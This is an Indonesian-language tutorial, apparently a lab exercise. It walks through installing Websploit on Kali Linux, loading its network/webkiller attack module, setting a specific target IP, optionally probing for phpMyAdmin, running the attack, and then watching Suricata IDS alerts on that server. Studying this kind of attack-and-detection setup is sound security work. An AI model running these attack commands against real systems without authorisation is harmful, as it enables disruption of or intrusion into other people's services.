### Pengertian Websploit

Websploit adalah salah satu _tools_ yang bisa digunakan untuk melakukan _penetration testing_ pada _website_ dan aplikasi berbasis web. Tool ini merupakan sebuah _framework_ yang cara kerjanya mirip dengan metasploit. Tool websploit ini dapat digunakan untuk mengetahui kelemahan (_vulnerable_) suatu sistem pada saat dilakukan _pentest_.

***

### Implementasi Penyerangan

Pertama, instal websploit pada Kali Linux

   `sudo apt-get install websploit`

Kedua, ketika `show modules`, lalu pilih network/webkiller dengan sintaks `use network/webkiller`

Ketiga, ketikan `set TARGET 139.180.219.239` untuk menentukan target penyerangan

Keempat,  ketika `set Interface wlan0` untuk pengguna WiFi dan `set Interface eth0` untuk pengguna jaringan selular biasa

Kelima, ketikan `show options` untuk memvalidasi target dan interface yang telah ditentukan barusan

Keenam, (opsional) ketik `use web/pma` modul untuk mendeteksi adanya PHPMyAdmin pada target yang dituju

Terakhir, ketik `run` untuk melakukan penyerangan.


### Melihat Hasil Penyerangan melalui log IDS Suricata

Setelah itu hasil penyerangan bisa di lihat menggunakan Putty dengan cara:

Pertama, isi Host Name (or IP Address) dengan 139.180.219.239

Kedua, lakukan login

Ketiga, ketikan `tail -f /var/log/suricata/fast.log`

Lalu akan muncul log informasi penyerangan.

